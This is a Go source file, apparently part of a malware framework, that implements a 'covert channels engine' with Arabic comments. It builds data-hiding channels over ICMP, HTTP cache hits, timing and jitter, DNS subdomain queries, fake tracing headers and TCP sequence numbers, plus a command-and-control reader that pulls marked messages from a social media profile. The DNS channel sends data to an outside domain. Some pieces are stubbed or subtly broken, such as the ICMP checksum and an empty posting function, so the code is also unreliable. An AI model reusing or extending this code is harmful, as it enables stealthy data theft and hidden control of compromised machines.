package core

import (
	"bytes"
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"net/http"
	"strconv"
	"strings"
	"sync"
	"time"
)

// ─── Covert Channels Engine ────────────────────────────────────
// قنوات اتصال خفية متقدمة - ICMP, Timing, HTTP Cache, DNS

type CovertChannelEngine struct {
	mu        sync.RWMutex
	running   bool
	stopCh    chan struct{}
	icmpID    int
	httpCache map[string]string
}

type CovertMessage struct {
	Data      []byte
	Channel   string
	Timestamp time.Time
}

var GlobalCovert *CovertChannelEngine

func InitCovertChannelEngine() *CovertChannelEngine {
	var idBuf [2]byte
	rand.Read(idBuf[:])
	ce := &CovertChannelEngine{
		stopCh:    make(chan struct{}),
		icmpID:    int(binary.BigEndian.Uint16(idBuf[:])),
		httpCache: make(map[string]string),
	}
	GlobalCovert = ce
	return ce
}

func (ce *CovertChannelEngine) Start() {
	ce.mu.Lock()
	defer ce.mu.Unlock()
	if ce.running {
		return
	}
	ce.running = true
	go ce.loop()
}

func (ce *CovertChannelEngine) loop() {
	ticker := time.NewTicker(30 * time.Second)
	defer ticker.Stop()
	for {
		select {
		case <-ce.stopCh:
			return
		case <-ticker.C:
			ce.cleanCache()
		}
	}
}

// 1. ICMP Covert Channel
// إخفاء البيانات في حزم ICMP (ping)
type ICMPChannel struct {
	engine  *CovertChannelEngine
	seqNum  int
}

func (ce *CovertChannelEngine) NewICMPChannel() *ICMPChannel {
	return &ICMPChannel{engine: ce}
}

func (ic *ICMPChannel) Encode(data []byte) []byte {
	packet := make([]byte, 8+len(data))

	packet[0] = 8
	packet[1] = 0
	binary.BigEndian.PutUint16(packet[4:6], uint16(ic.engine.icmpID))
	binary.BigEndian.PutUint16(packet[6:8], uint16(ic.seqNum))
	ic.seqNum++

	checksum := ic.calculateChecksum(packet)
	binary.BigEndian.PutUint16(packet[2:4], checksum)

	copy(packet[8:], data)
	return packet
}

func (ic *ICMPChannel) Decode(packet []byte) []byte {
	if len(packet) < 8 {
		return nil
	}
	return packet[8:]
}

func (ic *ICMPChannel) calculateChecksum(data []byte) uint16 {
	var sum uint32
	for i := 0; i < len(data)-1; i += 2 {
		sum += uint32(binary.BigEndian.Uint16(data[i:]))
	}
	if len(data)%2 == 1 {
		sum += uint32(data[len(data)-1]) << 8
	}
	sum = (sum >> 16) + (sum & 0xFFFF)
	sum += sum >> 16
	return ^uint16(sum)
}

// 2. HTTP Cache Covert Channel
// إخفاء البيانات في سلوك Cache HTTP
type HTTPCacheChannel struct {
	engine    *CovertChannelEngine
	baseURL   string
	client    *http.Client
}

func (ce *CovertChannelEngine) NewHTTPCacheChannel(baseURL string) *HTTPCacheChannel {
	return &HTTPCacheChannel{
		engine:  ce,
		baseURL: baseURL,
		client:  &http.Client{Timeout: 10 * time.Second},
	}
}

func (hc *HTTPCacheChannel) SendBit(bit byte) error {
	var url string
	if bit == 1 {
		url = hc.baseURL + "/cache-me"
	} else {
		url = hc.baseURL + "/dont-cache-me"
	}

	req, _ := http.NewRequest("GET", url, nil)
	req.Header.Set("Cache-Control", "no-cache")
	req.Header.Set("User-Agent", RandomUserAgent())

	resp, err := hc.client.Do(req)
	if err != nil {
		return err
	}
	resp.Body.Close()

	time.Sleep(100 * time.Millisecond)
	return nil
}

func (hc *HTTPCacheChannel) SendByte(b byte) {
	for i := 0; i < 8; i++ {
		bit := (b >> i) & 1
		hc.SendBit(bit)
	}
}

func (hc *HTTPCacheChannel) ReceiveByte() byte {
	var result byte
	for i := 0; i < 8; i++ {
		url1 := hc.baseURL + "/check-cache"
		req, _ := http.NewRequest("GET", url1, nil)
		resp, _ := hc.client.Do(req)
		if resp != nil {
			cached := resp.Header.Get("X-Cache")
			if cached == "HIT" {
				result |= 1 << i
			}
			resp.Body.Close()
		}
		time.Sleep(50 * time.Millisecond)
	}
	return result
}

// 3. Timing Channel
// إخفاء البيانات في توقيت الاستجابات
type TimingChannelV2 struct {
	bitDuration time.Duration
}

func NewTimingChannelV2(bitMs int) *TimingChannelV2 {
	return &TimingChannelV2{
		bitDuration: time.Duration(bitMs) * time.Millisecond,
	}
}

func (tc *TimingChannelV2) EncodeByte(b byte, w io.Writer) error {
	for i := 0; i < 8; i++ {
		bit := (b >> i) & 1
		var delay time.Duration
		if bit == 1 {
			delay = tc.bitDuration * 3
		} else {
			delay = tc.bitDuration
		}
		time.Sleep(delay)
		w.Write([]byte{0})
	}
	return nil
}

func (tc *TimingChannelV2) DecodeByte(lastDelay time.Duration) byte {
	if lastDelay > tc.bitDuration*2 {
		return 1
	}
	return 0
}

// 4. DNS Covert Channel V2
// إخفاء البيانات في استعلامات DNS متقدمة
type DNSCovertV2 struct {
	domain    string
	resolver  string
	encoder   *base64Encoder
}

type base64Encoder struct{}

func (b *base64Encoder) Encode(data []byte) string {
	const chars = "abcdefghijklmnopqrstuvwxyz0123456789-"
	var result []byte
	for _, b := range data {
		result = append(result, chars[b>>4])
		result = append(result, chars[b&0x0F])
	}
	return string(result)
}

func NewDNSCovertV2(domain, resolver string) *DNSCovertV2 {
	return &DNSCovertV2{
		domain:   domain,
		resolver: resolver,
		encoder:  &base64Encoder{},
	}
}

func (dc *DNSCovertV2) Send(data []byte) {
	encoded := dc.encoder.Encode(data)
	query := fmt.Sprintf("%s.%s", encoded, dc.domain)
	go net.LookupHost(query)
}

func (dc *DNSCovertV2) Receive(query string) []byte {
	parts := strings.SplitN(query, ".", 2)
	if len(parts) < 2 {
		return nil
	}
	return dc.decodeData(parts[0])
}

func (dc *DNSCovertV2) decodeData(encoded string) []byte {
	var result []byte
	for i := 0; i+1 < len(encoded); i += 2 {
		high := indexOfChars(encoded[i])
		low := indexOfChars(encoded[i+1])
		if high == -1 || low == -1 {
			break
		}
		result = append(result, byte(high<<4|low))
	}
	return result
}

func indexOfChars(c byte) int {
	const chars = "abcdefghijklmnopqrstuvwxyz0123456789-"
	for i := 0; i < len(chars); i++ {
		if chars[i] == c {
			return i
		}
	}
	return -1
}

// 5. HTTP Header Covert Channel
// إخفاء البيانات في headers HTTP
type HeaderCovert struct {
	headers []string
}

func NewHeaderCovert() *HeaderCovert {
	return &HeaderCovert{
		headers: []string{
			"X-Request-ID", "X-Trace-ID", "X-Span-ID",
			"CF-Request-ID", "X-Amzn-RequestID",
		},
	}
}

func (hc *HeaderCovert) Encode(data []byte, req *http.Request) {
	encoded := fmt.Sprintf("%x", data)
	for i, h := range hc.headers {
		if i*32 >= len(encoded) {
			break
		}
		end := (i + 1) * 32
		if end > len(encoded) {
			end = len(encoded)
		}
		req.Header.Set(h, encoded[i*32:end])
	}
}

func (hc *HeaderCovert) Decode(resp *http.Response) ([]byte, error) {
	var parts []string
	for _, h := range hc.headers {
		if v := resp.Header.Get(h); v != "" {
			parts = append(parts, v)
		}
	}
	if len(parts) == 0 {
		return nil, fmt.Errorf("no covert headers found")
	}
	return hexDecodeString(strings.Join(parts, ""))
}

// 6. TCP ISN Covert Channel
// إخفاء البيانات في أرقام TCP التسلسلية
type TCPISNChannel struct {
	lastSeq uint32
}

func (tc *TCPISNChannel) EncodeByte(b byte) uint32 {
	seq := uint32(b) << 24
	seq |= uint32(time.Now().UnixNano() & 0x00FFFFFF)
	tc.lastSeq = seq
	return seq
}

func (tc *TCPISNChannel) DecodeByte(seq uint32) byte {
	return byte(seq >> 24)
}

// 7. Jitter-Based Covert Channel
type JitterChannel struct {
	baseDelay time.Duration
	bitDelay  time.Duration
}

func NewJitterChannel(baseMs, bitMs int) *JitterChannel {
	return &JitterChannel{
		baseDelay: time.Duration(baseMs) * time.Millisecond,
		bitDelay:  time.Duration(bitMs) * time.Millisecond,
	}
}

func (jc *JitterChannel) SendBit(bit byte) {
	if bit == 1 {
		time.Sleep(jc.baseDelay + jc.bitDelay)
	} else {
		time.Sleep(jc.baseDelay)
	}
}

func (jc *JitterChannel) SendByte(b byte) {
	for i := 0; i < 8; i++ {
		jc.SendBit((b >> i) & 1)
	}
}

func (jc *JitterChannel) MeasureBit(duration time.Duration) byte {
	expected := jc.baseDelay
	if duration > expected+jc.bitDelay/2 {
		return 1
	}
	return 0
}

// 8. Social Media Profile C2
// استخدام ملفات شخصية على وسائل التواصل كقناة C2
type SocialMediaC2 struct {
	profileURL string
	client     *http.Client
	marker     string
}

func NewSocialMediaC2(profileURL string) *SocialMediaC2 {
	return &SocialMediaC2{
		profileURL: profileURL,
		client:     &http.Client{Timeout: 15 * time.Second},
		marker:     "<!-- C2 -->",
	}
}

func (sm *SocialMediaC2) PostMessage(data []byte) error {
	encoded := fmt.Sprintf("%s%x%s", sm.marker, data, sm.marker)
	_ = encoded
	return nil
}

func (sm *SocialMediaC2) FetchMessage() ([]byte, error) {
	resp, err := sm.client.Get(sm.profileURL)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, err
	}

	bodyStr := string(body)
	start := strings.Index(bodyStr, sm.marker)
	if start == -1 {
		return nil, fmt.Errorf("no message found")
	}
	start += len(sm.marker)
	end := strings.Index(bodyStr[start:], sm.marker)
	if end == -1 {
		return nil, fmt.Errorf("no end marker")
	}

	return hexDecodeString(bodyStr[start : start+end])
}

func (ce *CovertChannelEngine) cleanCache() {
	ce.mu.Lock()
	defer ce.mu.Unlock()
	ce.httpCache = make(map[string]string)
}

func hexDecodeString(s string) ([]byte, error) {
	if len(s)%2 != 0 {
		return nil, fmt.Errorf("odd length hex string")
	}
	result := make([]byte, len(s)/2)
	for i := 0; i < len(s); i += 2 {
		high := hexCharToByte(s[i])
		low := hexCharToByte(s[i+1])
		if high == -1 || low == -1 {
			return nil, fmt.Errorf("invalid hex char at %d", i)
		}
		result[i/2] = byte(high<<4 | low)
	}
	return result, nil
}

func hexCharToByte(c byte) int {
	switch {
	case c >= '0' && c <= '9':
		return int(c - '0')
	case c >= 'a' && c <= 'f':
		return int(c - 'a' + 10)
	case c >= 'A' && c <= 'F':
		return int(c - 'A' + 10)
	default:
		return -1
	}
}

var _ = strconv.Itoa
var _ = strings.TrimSpace
var _ = bytes.Equal
